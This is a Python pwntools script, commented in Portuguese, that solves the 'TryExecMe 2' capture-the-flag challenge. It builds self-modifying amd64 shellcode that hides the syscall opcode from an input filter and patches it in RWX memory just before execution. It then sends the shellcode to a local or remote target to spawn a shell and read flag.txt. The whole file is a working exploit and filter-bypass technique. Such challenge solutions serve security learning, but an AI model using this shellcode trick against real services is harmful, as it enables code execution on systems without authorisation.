#!/usr/bin/env python3
"""Resolve o filtro de opcodes de TryExecMe 2 com shellcode automodificável."""

import argparse

from pwn import asm, context, process, remote, shellcraft


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("target", help="IP remoto ou caminho do binário com --local")
    parser.add_argument("--local", action="store_true")
    parser.add_argument("--port", type=int, default=5002)
    parser.add_argument("--command", default="cat flag.txt")
    args = parser.parse_args()

    context.arch = "amd64"
    context.log_level = "error"
    original = asm(shellcraft.sh())
    assert original.endswith(b"\x0f\x05")
    # O filtro barra syscall (0f 05). A memória é RWX: alteramos 0e 05
    # para 0f 05 só depois da inspeção, imediatamente antes da execução.
    shellcode = original[:-2] + asm("inc byte ptr [rip]") + b"\x0e\x05"
    assert len(shellcode) < 0x80
    assert all(pair not in shellcode for pair in (b"\x0f\x05", b"\x0f\x34", b"\xcd\x80"))

    tube = process(args.target) if args.local else remote(args.target, args.port)
    tube.recvuntil(b"execute it: ")
    tube.send(shellcode)
    tube.recvuntil(b"Executing Spell...")
    tube.sendline(args.command.encode())
    print(tube.recvrepeat(2).decode(errors="replace"))
    tube.close()


if __name__ == "__main__":
    main()
